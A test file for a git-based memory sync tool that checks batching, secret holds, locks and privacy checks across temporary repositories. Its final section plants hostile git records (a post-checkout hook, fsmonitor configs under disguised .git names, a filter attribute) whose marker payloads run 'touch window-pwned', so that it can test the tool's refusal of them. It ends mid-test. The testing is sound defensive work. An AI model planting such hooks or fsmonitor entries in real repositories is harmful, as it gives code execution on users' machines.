/**
 * window.test.ts: the Mac's window (HUB/memory/window.ts) against the real keeper, in a three-repo rig built in
 * temp folders: a bare "github", a "hub" record clone the keeper commits to, and a "mac" clone the window ships
 * from. The real gitleaks and trufflehog run. Secret-shaped fixtures are made at run time and exist only in the
 * temp folders. Design: HUB/memory/DESIGN.md section 3.1; criteria ISC-220 to ISC-253 in HUB/ISA.md.
 */
import { afterAll, describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { type KeeperConfig, probe as hubProbe, tick as keeperTick } from "../memory/keeper";
import { pathLabel } from "../memory/owners";
import { bringHubFiles, loadState, plist, readMode, release, resolvePin, takeLock, tick, type VigilEvent, type WindowConfig, writeMode } from "../memory/window";
// Round-three names, read through the namespace so this file still loads against a window.ts that lacks them.
import * as W from "../memory/window";

const T = 180_000;
const roots: string[] = [];
afterAll(() => { for (const r of roots) rmSync(r, { recursive: true, force: true }); });

const sh = (cwd: string, args: string[], input?: string) => {
  const r = spawnSync("git", ["-c", "core.hooksPath=/dev/null", "-c", "user.name=session", "-c", "user.email=s@s", ...args], { cwd, encoding: "utf8", input });
  if (r.status !== 0) throw new Error(`git ${args.join(" ")}: ${r.stderr}`);
  return r.stdout.trim();
};
const token = () => "ghp_" + randomBytes(30).toString("base64").replace(/[^A-Za-z0-9]/g, "").padEnd(36, "z").slice(0, 36);
/** An employer term, spelled so this file adds no employer-term line itself. */
const TERM = ["A", "C", "M", "E"].join("");
const GUARD = `#!/bin/sh
git diff --cached --name-only -z --diff-filter=ACMRT -- \\
  ':(top,glob)**/.env' ':(top,glob)**/.env.*' \\
  ':(top,glob,exclude)**/.env.age' ':(top,glob,exclude)**/.env.age.meta.json' \\
  ':(top,glob,exclude)**/.env.example' ':(top,glob,exclude)**/.env.sample' ':(top,glob,exclude)**/.env.template' \\
  >"$list" ||
  fail "x"
`;
const GIB = 1024 ** 3;

interface Rig {
  root: string; gh: string; hub: string; mac: string;
  w: WindowConfig; k: KeeperConfig; clock: { now: Date }; events: VigilEvent[];
  write: (path: string, text: string | null) => void;
  read: (path: string) => string | null;
  show: (ref: string, path: string) => string | null;
  ref: (name: string) => string | null;
  advance: (s?: number) => void;
}

function rig(files: Record<string, string> = {}): Rig {
  const root = mkdtempSync(join(tmpdir(), "hub-wintest-"));
  roots.push(root);
  const gh = join(root, "github.git"), hub = join(root, "hub"), mac = join(root, "mac"), guard = join(root, "pre-commit");
  writeFileSync(guard, GUARD);
  sh(root, ["init", "-q", "--bare", "-b", "main", gh]);
  sh(root, ["clone", "-q", gh, mac]);
  const seed: Record<string, string> = {
    ".gitignore": ".hub-sync/\nMEMORY/OBSERVABILITY/\n", "PRINCIPAL/PRINCIPAL_MEMORY.md": "# memory\n", "PROJECTS.md": "# projects\n",
    "MEMORY/STATE/work.json": JSON.stringify({ sessions: {} }), "notes/a.md": "a\n", "MEMORY/HUB/probe.json": '{"nonce":"hub"}\n',
    "MEMORY/LEDGER/events.jsonl": '{"n":0}\n', ...files,
  };
  for (const [p, t] of Object.entries(seed)) { mkdirSync(dirname(join(mac, p)), { recursive: true }); writeFileSync(join(mac, p), t); }
  sh(mac, ["add", "-A"]);
  sh(mac, ["commit", "-qm", "seed"]);
  sh(mac, ["push", "-q", "origin", "HEAD:refs/heads/main"]);
  sh(root, ["clone", "-q", gh, hub]);
  sh(hub, ["config", "core.symlinks", "false"]);
  const clock = { now: new Date("2026-12-08T12:00:00Z") };
  const events: VigilEvent[] = [];
  const scanners = { gitleaks: "gitleaks", trufflehog: "trufflehog" };
  const w: WindowConfig = {
    repo: mac, remote: gh, stateDir: join(root, "wstate"), logFile: join(mac, "MEMORY/OBSERVABILITY/memory-window.jsonl"), guardFile: guard, scanners,
    hooksPath: null, privateCheck: async () => "private", host: "test-mac", vigil: (e) => events.push(e),
    freeBytes: () => 100 * GIB, floorBytes: 5 * GIB, now: () => clock.now,
  };
  const k: KeeperConfig = {
    record: hub, stateDir: join(root, "kstate"), stateName: "keeper", shadow: false, guardFile: guard, scanners,
    privateCheck: async () => "private", macOnline: () => null, mirror: () => ({ ok: true, detail: "" }), now: () => clock.now,
  };
  writeMode(w.stateDir, "m2");
  const write = (path: string, text: string | null) => {
    const f = join(mac, path);
    if (text === null) { rmSync(f, { force: true }); return; }
    mkdirSync(dirname(f), { recursive: true }); writeFileSync(f, text);
  };
  const read = (path: string) => { try { return readFileSync(join(mac, path), "utf8"); } catch { return null; } };
  const show = (ref: string, path: string) => { const r = spawnSync("git", ["show", `${ref}:${path}`], { cwd: gh, encoding: "utf8" }); return r.status === 0 ? r.stdout : null; };
  const ref = (name: string) => { const r = spawnSync("git", ["rev-parse", "-q", "--verify", name], { cwd: gh, encoding: "utf8" }); return r.status === 0 ? r.stdout.trim() : null; };
  const advance = (s = 300) => { clock.now = new Date(clock.now.getTime() + s * 1000); };
  return { root, gh, hub, mac, w, k, clock, events, write, read, show, ref, advance };
}
const head = (r: Rig) => sh(r.mac, ["rev-parse", "HEAD"]);
const isAnc = (repo: string, a: string, b: string) => spawnSync("git", ["merge-base", "--is-ancestor", a, b], { cwd: repo }).status === 0;
const parents = (repo: string, c: string) => sh(repo, ["rev-list", "--parents", "-n", "1", c]).split(" ").slice(1);
const trailers = (repo: string, c: string) => sh(repo, ["log", "-1", "--format=%B", c]);
/** A hash of every file under the Mac's tree outside .git, to prove the window wrote nothing there. */
const treeHash = (dir: string, skip: string[] = []) => {
  const h = createHash("sha256");
  const walk = (d: string, rel: string) => {
    for (const n of readdirSync(d).sort()) {
      const p = join(d, n), rp = rel ? `${rel}/${n}` : n;
      if (rp === ".git" || skip.some((s) => rp === s || rp.startsWith(`${s}/`))) continue;
      try { walk(p, rp); } catch { h.update(rp); h.update(readFileSync(p)); }
    }
  };
  walk(dir, "");
  return h.digest("hex");
};

describe("mac to hub (ISC-224, ISC-235)", () => {
  test("a Mac write ships as a batch on mac-outbox only, the keeper takes it into main, and no remote is added on the Mac", async () => {
    const r = rig();
    const remotes = sh(r.mac, ["remote", "-v"]);
    r.write("notes/a.md", "a\nfrom the mac\n");
    r.write("MEMORY/HUB/probe.json", '{"nonce":"the mac must not ship this"}\n');
    const t = await tick(r.w, { shadow: false });
    expect(t.result).toBe("shipped batch 1");
    expect(r.ref("refs/heads/mac-outbox")).toBe(t.commit!);
    expect(parents(r.gh, t.commit!)).toEqual([r.ref("refs/heads/main")!]);
    expect(r.show("refs/heads/mac-outbox", "MEMORY/HUB/probe.json")).toBe('{"nonce":"hub"}\n');
    expect(trailers(r.gh, t.commit!)).toContain("Mac-Seq: 1");
    // The batch exists only in the remote and the throwaway: the Mac's real store did not get it.
    expect(spawnSync("git", ["cat-file", "-e", t.commit!], { cwd: r.mac }).status).not.toBe(0);
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    expect(r.show("refs/heads/main", "notes/a.md")).toBe("a\nfrom the mac\n");
    expect(readFileSync(join(r.hub, "notes/a.md"), "utf8")).toBe("a\nfrom the mac\n");
    expect(sh(r.mac, ["remote", "-v"])).toBe(remotes);
    expect(sh(r.gh, ["for-each-ref", "--format=%(refname)", "refs/heads/"]).split("\n").sort()).toEqual(["refs/heads/mac-outbox", "refs/heads/main"]);
  }, T);
});

describe("hub to mac, never clobbers (ISC-225, ISC-230)", () => {
  test("a hub write reaches the Mac's working tree, main moves forward to the record, and nothing else in the tree is written", async () => {
    const r = rig();
    const nonce = hubProbe(r.k, r.clock.now);
    expect((await keeperTick(r.k)).result).toBe("committed hub changes");
    r.write("notes/a.md", "a\nunshipped mac change\n");
    const before = treeHash(r.mac, ["MEMORY/HUB", "MEMORY/OBSERVABILITY"]);
    const old = head(r);
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.hub?.written).toBe(1);
    expect(t.hub?.conflicts).toEqual([]);
    expect(JSON.parse(r.read("MEMORY/HUB/probe.json")!).nonce).toBe(nonce);
    expect(treeHash(r.mac, ["MEMORY/HUB", "MEMORY/OBSERVABILITY"])).toBe(before);
    expect(head(r)).toBe(r.ref("refs/heads/main")!);
    expect(isAnc(r.mac, old, head(r))).toBe(true);
    // The unshipped change is still in the working tree and shipped in this tick's batch.
    expect(r.read("notes/a.md")).toBe("a\nunshipped mac change\n");
    expect(r.show("refs/heads/mac-outbox", "notes/a.md")).toBe("a\nunshipped mac change\n");
  }, T);

  test("a Mac process that wrote a hub-owned file gets it saved under .hub-sync/conflicts first; a file the record drops is left in place", async () => {
    const r = rig({ "MEMORY/HUB/old.json": "{}\n" });
    r.write("MEMORY/HUB/probe.json", '{"nonce":"written on the mac"}\n');
    hubProbe(r.k, r.clock.now);
    rmSync(join(r.hub, "MEMORY/HUB/old.json"));
    expect((await keeperTick(r.k)).result).toBe("committed hub changes");
    const t = await tick(r.w, { shadow: false });
    expect(t.result).toBe("nothing to ship");
    expect(t.hub?.conflicts).toEqual([pathLabel("MEMORY/HUB/probe.json", true)]); // hub-named paths leave the window by id only (round three)
    const conf = join(r.mac, ".hub-sync", "conflicts");
    const stamp = readdirSync(conf)[0];
    expect(readFileSync(join(conf, stamp, "MEMORY/HUB/probe.json"), "utf8")).toBe('{"nonce":"written on the mac"}\n');
    expect(r.read("MEMORY/HUB/probe.json")).not.toContain("written on the mac");
    expect(r.read("MEMORY/HUB/old.json")).toBe("{}\n");
    expect(r.events.some((e) => e.title.includes("hub-owned"))).toBe(true);
  }, T);
});

describe("offline drain on the Mac (ISC-226, ISC-238)", () => {
  test("writes made while the remote is unreachable wait in the working tree and ship in order when it answers; six failures raise the lag alert", async () => {
    const r = rig();
    const good = r.w.remote;
    const closed: WindowConfig = { ...r.w, remote: "ssh://127.0.0.1:1/nowhere.git", remoteEnv: { GIT_SSH_COMMAND: "ssh -o BatchMode=yes -o ConnectTimeout=3" } };
    const lines: string[] = ['{"n":0}'];
    for (let i = 1; i <= 6; i++) {
      lines.push(`{"n":${i}}`);
      r.write("MEMORY/LEDGER/events.jsonl", lines.join("\n") + "\n");
      r.advance();
      const t = await tick(closed, { shadow: false });
      expect(t.result).toStartWith("failed: fetch");
    }
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
    r.advance();
    await tick(closed, { shadow: false });
    expect(r.events.some((e) => e.key === "lag")).toBe(true);
    r.advance();
    const t = await tick({ ...r.w, remote: good }, { shadow: false });
    expect(t.result).toBe("shipped batch 1");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    expect(r.show("refs/heads/main", "MEMORY/LEDGER/events.jsonl")).toBe(lines.join("\n") + "\n");
    expect(loadState(r.w).failStreak).toBe(0);
  }, T);
});

describe("no commit unreachable: folds and pins (ISC-245)", () => {
  test("a session commit rides as the batch's second parent, the record descends from it, and main only moves forward", async () => {
    const r = rig();
    r.write("notes/session.md", "committed by a session\n");
    sh(r.mac, ["add", "notes/session.md"]);
    sh(r.mac, ["commit", "-qm", "session work"]);
    const session = head(r);
    r.write("notes/a.md", "a\nuncommitted\n");
    const t = await tick(r.w, { shadow: false });
    expect(t.folded).toBe(1);
    expect(parents(r.gh, t.commit!)[1]).toBe(session);
    expect(trailers(r.gh, t.commit!)).toContain(`Mac-Folded: ${session} session work`);
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    expect(isAnc(r.gh, session, r.ref("refs/heads/main")!)).toBe(true);
    r.advance();
    const t2 = await tick(r.w, { shadow: false });
    expect(t2.forward).toContain("main moved forward");
    expect(head(r)).toBe(r.ref("refs/heads/main")!);
    expect(isAnc(r.mac, session, head(r))).toBe(true);
    expect(r.read("notes/a.md")).toBe("a\nuncommitted\n");
  }, T);

  test("three session commits between ticks ride the batch; a fourth that touches a held path is pinned; every commit stays reachable and main never moves back", async () => {
    const r = rig();
    const commits: string[] = [];
    for (let i = 1; i <= 3; i++) {
      r.write(`notes/s${i}.md`, `session ${i}\n`);
      sh(r.mac, ["add", "-A"]);
      sh(r.mac, ["commit", "-qm", `session ${i}`]);
      commits.push(head(r));
    }
    const pre1 = head(r);
    const t1 = await tick(r.w, { shadow: false });
    expect(t1.folded).toBe(1);
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    for (const c of commits) expect(isAnc(r.gh, c, r.ref("refs/heads/main")!)).toBe(true);
    r.advance();
    await tick(r.w, { shadow: false });
    expect(isAnc(r.mac, pre1, head(r))).toBe(true);
    r.write("PROJECTS.md", "# projects\nheld edit\n");
    sh(r.mac, ["add", "-A"]);
    sh(r.mac, ["commit", "-qm", "session 4 touches a held path"]);
    const fourth = head(r);
    r.advance();
    const t2 = await tick(r.w, { shadow: false });
    expect(t2.pinned).toBe(1);
    const pinned = sh(r.mac, ["for-each-ref", "--format=%(objectname)", "refs/mac-folded/"]).split("\n");
    expect(pinned).toContain(fourth);
    for (const c of [...commits, fourth]) {
      const onRemote = isAnc(r.gh, c, r.ref("refs/heads/main")!) || isAnc(r.gh, c, r.ref("refs/heads/mac-outbox")!);
      const onPin = spawnSync("git", ["merge-base", "--is-ancestor", c, fourth], { cwd: r.mac }).status === 0;
      expect(onRemote || onPin).toBe(true);
    }
    expect(head(r)).toBe(fourth);
  }, T);

  test("a session commit that touches a held path is pinned, never dropped: batches ship single-parent, main stays put until resolve-pin", async () => {
    const r = rig();
    r.write("PROJECTS.md", "# projects\nan edit Max has not released\n");
    r.write("notes/b.md", "b\n");
    sh(r.mac, ["add", "-A"]);
    sh(r.mac, ["commit", "-qm", "session commit with a held path"]);
    const session = head(r);
    const t = await tick(r.w, { shadow: false });
    expect(t.pinned).toBe(1);
    expect(parents(r.gh, t.commit!)).toHaveLength(1);
    expect(sh(r.mac, ["rev-parse", "refs/mac-folded/1"])).toBe(session);
    expect(r.show("refs/heads/mac-outbox", "notes/b.md")).toBe("b\n");
    expect(r.show("refs/heads/mac-outbox", "PROJECTS.md")).toBe("# projects\n");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    r.advance();
    await tick(r.w, { shadow: false });
    expect(head(r)).toBe(session); // main stays put while pinned
    const rp = resolvePin(r.w, 1);
    expect(rp.ok).toBe(true);
    expect(head(r)).toBe(r.ref("refs/heads/main")!);
    expect(isAnc(r.mac, session, sh(r.mac, ["rev-parse", "refs/mac-folded/1"]))).toBe(true);
    expect(r.read("PROJECTS.md")).toContain("an edit Max has not released");
  }, T);
});

describe("shadow (design 3.1)", () => {
  test("a shadow tick ships a batch but leaves the real HEAD, the real index and every hub-owned file alone", async () => {
    const r = rig();
    writeMode(r.w.stateDir, "shadow");
    hubProbe(r.k, r.clock.now);
    await keeperTick(r.k);
    r.write("notes/a.md", "a\nshadow\n");
    sh(r.mac, ["add", "notes/a.md"]);
    const index = readFileSync(join(r.mac, ".git/index"));
    const h = head(r);
    const hubFile = r.read("MEMORY/HUB/probe.json");
    const t = await tick(r.w, { shadow: true });
    expect(t.result).toBe("shipped batch 1");
    expect(head(r)).toBe(h);
    expect(readFileSync(join(r.mac, ".git/index")).equals(index)).toBe(true);
    expect(r.read("MEMORY/HUB/probe.json")).toBe(hubFile);
    expect(readMode(r.w.stateDir)).toBe("shadow");
  }, T);

  test("a dry tick builds and scans but sends nothing and keeps no state", async () => {
    const r = rig();
    r.write("notes/a.md", "a\ndry\n");
    const t = await tick(r.w, { shadow: false, dry: true, timing: true });
    expect(t.result).toBe("dry run: built and scanned, nothing sent");
    expect(t.ms?.total).toBeGreaterThan(0);
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
    expect(existsSync(join(r.w.stateDir, "state.json"))).toBe(false);
  }, T);
});

describe("holds on the Mac: env path held, held paths, quarantine, torn line, mass delete (ISC-227, ISC-229, ISC-231, ISC-234, ISC-246, ISC-247)", () => {
  test("an env file, an employer line, PROJECTS.md, a torn JSONL line and a flagged file stay on the Mac by path and rule; the rest ships; no value is logged", async () => {
    const r = rig();
    const value = token();
    r.write("config/.env", "NOT_A_REAL_KEY=1\n");
    r.write("notes/work.md", `notes\nmeeting at ${TERM} today\n`);
    r.write("PROJECTS.md", "# projects\nchanged\n");
    r.write("MEMORY/LEDGER/events.jsonl", '{"n":0}\n{"n":1');
    r.write("notes/creds.txt", `token = "${value}"\n`);
    r.write("notes/fine.md", "this ships\n");
    const t = await tick(r.w, { shadow: false });
    expect(t.result).toBe("shipped batch 1");
    const rules = Object.fromEntries(t.holds!.map((h) => [h.path, h.rule]));
    expect(rules["config/.env"]).toBe("env-path");
    expect(rules["notes/work.md"]).toBe("employer-term");
    expect(rules["PROJECTS.md"]).toBe("held");
    expect(rules["MEMORY/LEDGER/events.jsonl"]).toBe("torn");
    expect(rules["notes/creds.txt"]).toBe("scanner");
    const ob = "refs/heads/mac-outbox";
    expect(r.show(ob, "notes/fine.md")).toBe("this ships\n");
    expect(r.show(ob, "config/.env")).toBeNull();
    expect(r.show(ob, "notes/work.md")).toBeNull();
    expect(r.show(ob, "notes/creds.txt")).toBeNull();
    expect(r.show(ob, "PROJECTS.md")).toBe("# projects\n");
    expect(r.show(ob, "MEMORY/LEDGER/events.jsonl")).toBe('{"n":0}\n');
    const msg = trailers(r.gh, t.commit!);
    expect(msg).toContain("Mac-Quarantined: notes/creds.txt scanner");
    expect(msg).toContain("Mac-Torn: MEMORY/LEDGER/events.jsonl torn");
    // The value is in no log, state file, event or remote object outside the Mac's own file.
    const everything = [readFileSync(r.w.logFile, "utf8"), readFileSync(join(r.w.stateDir, "state.json"), "utf8"), JSON.stringify(r.events), JSON.stringify(t), msg].join("\n");
    expect(everything).not.toContain(value);
    expect(spawnSync("git", ["grep", "-q", value, ob], { cwd: r.gh }).status).not.toBe(0);
    // The Mac's working tree keeps every held file as it was.
    expect(r.read("notes/creds.txt")).toContain(value);
    expect(r.read("config/.env")).toBe("NOT_A_REAL_KEY=1\n");
    // The keeper takes the clean part only.
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    expect(r.show("refs/heads/main", "notes/fine.md")).toBe("this ships\n");
    expect(r.show("refs/heads/main", "notes/work.md")).toBeNull();
    // With the secrets guard missing the window ships nothing.
    r.advance();
    r.write("notes/fine.md", "this ships\nand this would, with a guard\n");
    const noGuard = await tick({ ...r.w, guardFile: join(r.root, "no-such-guard") }, { shadow: false });
    expect(noGuard.result).toStartWith("failed");
    expect(r.show(ob, "notes/fine.md")).toBe("this ships\n");
    // A logged release lets PROJECTS.md ship.
    release(r.w, { path: "PROJECTS.md" }, "test");
    r.advance();
    await tick(r.w, { shadow: false });
    expect(r.show(ob, "PROJECTS.md")).toBe("# projects\nchanged\n");
  }, T);

  test("a torn line held three ticks running raises an alert; more than 50 deletions are held while an edit ships", async () => {
    const files: Record<string, string> = {};
    for (let i = 0; i < 60; i++) files[`bulk/f${i}.md`] = `${i}\n`;
    const r = rig(files);
    r.write("MEMORY/LEDGER/events.jsonl", '{"n":0}\n{"n":1');
    for (let i = 0; i < 3; i++) { r.advance(); await tick(r.w, { shadow: false }); }
    expect(r.events.some((e) => e.key === "torn" && e.summary.includes("MEMORY/LEDGER/events.jsonl"))).toBe(true);
    for (let i = 0; i < 60; i++) r.write(`bulk/f${i}.md`, null);
    r.write("notes/a.md", "a\nedit beside a mass delete\n");
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.holds!.filter((h) => h.rule === "mass-delete")).toHaveLength(60);
    expect(r.show("refs/heads/mac-outbox", "bulk/f0.md")).toBe("0\n");
    expect(r.show("refs/heads/mac-outbox", "notes/a.md")).toBe("a\nedit beside a mass delete\n");
    for (let i = 0; i < 60; i++) expect(r.read(`bulk/f${i}.md`)).toBeNull(); // the window never puts files back on the Mac
  }, T);
});

describe("disk floor, locks and checks (ISC-248, ISC-232, ISC-238)", () => {
  test("under the free-space floor nothing ships and an alert is raised", async () => {
    const r = rig();
    r.write("notes/a.md", "a\nlow disk\n");
    const t = await tick({ ...r.w, freeBytes: () => 2 * GIB }, { shadow: false });
    expect(t.result).toContain("under the 5.0 GiB floor");
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
    expect(r.events.some((e) => e.key === "disk-floor")).toBe(true);
  }, T);

  test("a repository not confirmed private gets nothing", async () => {
    const r = rig();
    r.write("notes/a.md", "a\npublic?\n");
    for (const a of ["public", "unknown", "gone"] as const) {
      const t = await tick({ ...r.w, privateCheck: async () => a }, { shadow: false });
      expect(t.result).toContain("not confirmed private");
    }
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
  }, T);

  test("a live lock is respected; a lock whose pid is gone, or older than ten minutes, is taken over and logged", async () => {
    const r = rig();
    mkdirSync(r.w.stateDir, { recursive: true });
    const lock = join(r.w.stateDir, "lock");
    writeFileSync(lock, JSON.stringify({ pid: process.pid, started: r.clock.now.toISOString() }));
    expect((await tick(r.w, { shadow: false })).result).toBe("another tick holds the lock");
    writeFileSync(lock, JSON.stringify({ pid: 999_999, started: r.clock.now.toISOString() }));
    expect(takeLock(r.w, r.clock.now).takeover).toContain("999999");
    writeFileSync(lock, JSON.stringify({ pid: process.pid, started: new Date(r.clock.now.getTime() - 11 * 60_000).toISOString() }));
    r.write("notes/a.md", "a\nafter a stale lock\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect(readFileSync(r.w.logFile, "utf8")).toContain("lock takeover");
  }, T);

  test("the LaunchAgent runs tick every 300 s at low priority and carries no secret", () => {
    const p = plist({ label: "com.lifeos.memory-window", bun: "/b/bun", script: "/s/window.ts", stateDir: "/st", env: { PATH: "/usr/bin" } });
    expect(p).toContain("<integer>300</integer>");
    expect(p).toContain("<string>tick</string>");
    expect(p).toContain("<key>LowPriorityIO</key><true/>");
    expect(p).not.toMatch(/KEY|TOKEN|SECRET/);
  });
});

describe("rehearsal wiring (design 7)", () => {
  test("with no overrides the keeper config is the real one; the rehearsal overrides move record, run copy, state and prompt off the real names", async () => {
    const { hubConfig, localRemotePrivate } = await import("../memory/keeper");
    const real = hubConfig(false, {});
    expect(real.record.endsWith("/lifeos-memory")).toBe(true);
    expect(real.stateDir.endsWith("/hub-state")).toBe(true);
    const r = rig();
    const env = { HUB_STATE_DIR_MEMORY: join(r.root, "st"), HUB_MEMORY_RECORD: r.hub, HUB_MEMORY_MIRROR: join(r.root, "mirror"), HUB_MEMORY_PROMPT: "off", HUB_MEMORY_PRIVATE: "local-remote" };
    const reh = hubConfig(false, env);
    expect(reh.record).toBe(r.hub);
    expect(reh.stateDir).toBe(join(r.root, "st"));
    expect(await reh.privateCheck()).toBe("private"); // origin is a local bare path
    expect(localRemotePrivate(r.mac)).toBe("private");
    sh(r.mac, ["remote", "set-url", "origin", "https://github.com/x/y.git"]);
    expect(localRemotePrivate(r.mac)).toBe("unknown");
    // The run copy uses GNU rsync flags (--no-links, --chmod); the Mac ships openrsync, so this half runs on the hub only.
    if (process.platform === "linux") {
      const m = reh.mirror!(sh(r.hub, ["rev-parse", "HEAD"]));
      expect(m).toEqual({ ok: true, detail: "prompt off (rehearsal)" });
      expect(readFileSync(join(r.root, "mirror", "notes/a.md"), "utf8")).toBe("a\n");
    }
  }, T);

  test("the rehearsal rollback profile names only scratch paths, carries no write key, and honours HUB_SSH_PORT", async () => {
    const { profile, sshOpts, rehearsalPullUnit, REHEARSAL_KEEPER_ENV } = await import("../memory/rollback");
    const p = profile("rehearsal");
    for (const v of [p.macRepo, p.windowState, p.hubRecord, p.hubModeFile, p.hubMirror, p.hubStateDir, p.readUrl]) expect(v).toContain("m2-rehearsal");
    expect(p.writeAlias).toBeNull();
    expect(p.writeKey).toBeNull();
    expect(p.keeperEnv).toBe(REHEARSAL_KEEPER_ENV);
    for (const k of ["HUB_STATE_DIR_MEMORY", "HUB_MEMORY_RECORD", "HUB_MEMORY_MIRROR", "HUB_MEMORY_PROMPT=off", "HUB_MEMORY_PRIVATE=local-remote"]) expect(REHEARSAL_KEEPER_ENV).toContain(k);
    expect(REHEARSAL_KEEPER_ENV).not.toMatch(/lifeos-memory|hub-state|srv/);
    expect(rehearsalPullUnit()).not.toMatch(/lifeos-memory|hub-memory|hub-state/);
    const real = profile("real");
    expect(real.writeAlias).toBe("gh-lifeos-memory-rw");
    expect(real.keeperEnv).toBe("");
    const before = process.env.HUB_SSH_PORT;
    process.env.HUB_SSH_PORT = "1";
    expect(sshOpts()).toContain("Port=1");
    delete process.env.HUB_SSH_PORT;
    expect(sshOpts().join(" ")).not.toContain("Port=");
    if (before) process.env.HUB_SSH_PORT = before;
  });
});

// ── Hostile records: paths git itself would refuse (security finding, window round) ──

/** A tree of `entries` built with mktree, so no git check sees the names on the way in. */
function plumbTree(repo: string, entries: Array<{ mode: string; oid: string; path: string }>): string {
  const lines: string[] = [];
  const dirs = new Map<string, Array<{ mode: string; oid: string; path: string }>>();
  for (const e of entries) {
    const i = e.path.indexOf("/");
    if (i < 0) { lines.push(`${e.mode} blob ${e.oid}\t${e.path}`); continue; }
    const d = e.path.slice(0, i);
    if (!dirs.has(d)) dirs.set(d, []);
    dirs.get(d)!.push({ ...e, path: e.path.slice(i + 1) });
  }
  for (const [d, sub] of dirs) lines.push(`040000 tree ${plumbTree(repo, sub)}\t${d}`);
  return sh(repo, ["mktree", "-z"], lines.join("\0") + "\0");
}
/** A commit on `base` in `repo` that adds or replaces `files` (path to [mode, text]) by plumbing. */
function plumbCommit(repo: string, base: string, files: Record<string, [string, string]>, msg = "hostile record"): string {
  const entries = sh(repo, ["ls-tree", "-r", "-z", base]).split("\0").filter(Boolean).map((l) => {
    const t = l.indexOf("\t");
    const [mode, , oid] = l.slice(0, t).split(" ");
    return { mode, oid, path: l.slice(t + 1) };
  }).filter((e) => !(e.path in files));
  for (const [path, [mode, text]] of Object.entries(files)) entries.push({ mode, oid: sh(repo, ["hash-object", "-w", "--stdin"], text), path });
  return sh(repo, ["commit-tree", plumbTree(repo, entries), "-p", base, "-m", msg]);
}
const HOOK = "#!/bin/sh\ntouch \"$HOME/window-pwned\"\n";
const HOSTILE: Record<string, [string, string]> = {
  "MEMORY/HUB/x/.git/hooks/post-checkout": ["100755", HOOK],
  "MEMORY/HUB/x/.git/config": ["100644", "[core]\n\tfsmonitor = touch window-pwned\n"],
  "MEMORY/HUB/y/.GIT/config": ["100644", "[core]\n\tfsmonitor = touch window-pwned\n"],
  "MEMORY/HUB/z/.g‌it/config": ["100644", "[core]\n\tfsmonitor = touch window-pwned\n"],
  "MEMORY/HUB/w/git~1/config": ["100644", "[core]\n\tfsmonitor = touch window-pwned\n"],
  "MEMORY/HUB/.gitattributes": ["100644", "* filter=pwn\n"],
  "MEMORY/HUB/probe.json.hub-sync-tmp": ["100644", "{}\n"],
};
const GOOD: Record<string, [string, string]> = { "MEMORY/HUB/good.json": ["100644", '{"ok":true}\n'], "MEMORY/HUB/keeper/data.jsonl": ["100755", '{"n":1}\n'] };
/** Every path under `dir` (relative), symlinks included, never followed. */
const listAll = (dir: string): string[] => {
  const out: string[] = [];
  const walk = (d: string, rel: string) => {
    for (const n of readdirSync(d)) {
      const rp = rel ? `${rel}/${n}` : n;
      out.push(rp);
      if (lstatSync(join(d, n)).isDirectory()) walk(join(d, n), rp);
    }
  };
  if (existsSync(dir)) walk(dir, "");
  return out.sort();
};

describe("the window refuses paths git would refuse (security finding, window)", () => {
  test("a record carrying .git, .GIT, HFS-ignorable, 8.3 and git control names writes none of them, reports each with a reason, and writes data files 0644", () => {
    const r = rig();
    const bad = plumbCommit(r.mac, "HEAD", { ...HOSTILE, ...GOOD });
    const h = bringHubFiles(r.w, bad, null, r.clock.now);
    expect([...h.written].sort()).toEqual(["MEMORY/HUB/good.json", "MEMORY/HUB/keeper/data.jsonl"]);
    for (const p of Object.keys(HOSTILE)) {
      const s = h.skipped.find((x) => x.path === p);
      expect(s?.reason ?? `not reported: ${p}`).toMatch(/^(a |reserved|git )/);
    }
    expect(listAll(join(r.mac, "MEMORY/HUB"))).toEqual(["good.json", "keeper", "keeper/data.jsonl", "probe.json"]);
    expect(statSync(join(r.mac, "MEMORY/HUB/keeper/data.jsonl")).mode & 0o777).toBe(0o644);
    expect(statSync(join(r.mac, "MEMORY/HUB/good.json")).mode & 0o777).toBe(0o644);
  }, T);

  test("a symlink waiting at a temp name is never written through, and the target stays a regular file", async () => {
    const r = rig();
    const outside = join(r.root, "outside.txt");
    symlinkSync(outside, join(r.mac, "MEMORY/HUB/probe.json.hub-sync-tmp"));
    const nonce = hubProbe(r.k, r.clock.now);
    expect((await keeperTick(r.k)).result).toBe("committed hub changes");
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.hub?.written).toBe(1);
    expect(existsSync(outside)).toBe(false);
    expect(lstatSync(join(r.mac, "MEMORY/HUB/probe.json")).isSymbolicLink()).toBe(false);
    expect(JSON.parse(r.read("MEMORY/HUB/probe.json")!).nonce).toBe(nonce);
    expect(listAll(join(r.mac, "MEMORY/HUB")).filter((p) => p.includes("hub-sync"))).toEqual(["probe.json.hub-sync-tmp"]);
  }, T);

  test("a fetch that would bring a .git tree is refused by git's own object checks, and nothing is written", async () => {
    const r = rig();
    const evil = join(r.root, "evil");
    sh(r.root, ["clone", "-q", r.gh, evil]);
    const bad = plumbCommit(evil, "HEAD", HOSTILE);
    sh(evil, ["push", "-q", "origin", `+${bad}:refs/heads/main`]);
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.result).toMatch(/^failed: fetch from the record's remote failed.*hasDotgit/);
    expect(sh(r.mac, ["rev-parse", "refs/remotes/origin/main"])).not.toBe(bad);
    expect(listAll(join(r.mac, "MEMORY/HUB"))).toEqual(["probe.json"]);
  }, T);

  test("hostile objects the Mac already holds still never reach the tree: the refusal is logged and alerted by path and reason", async () => {
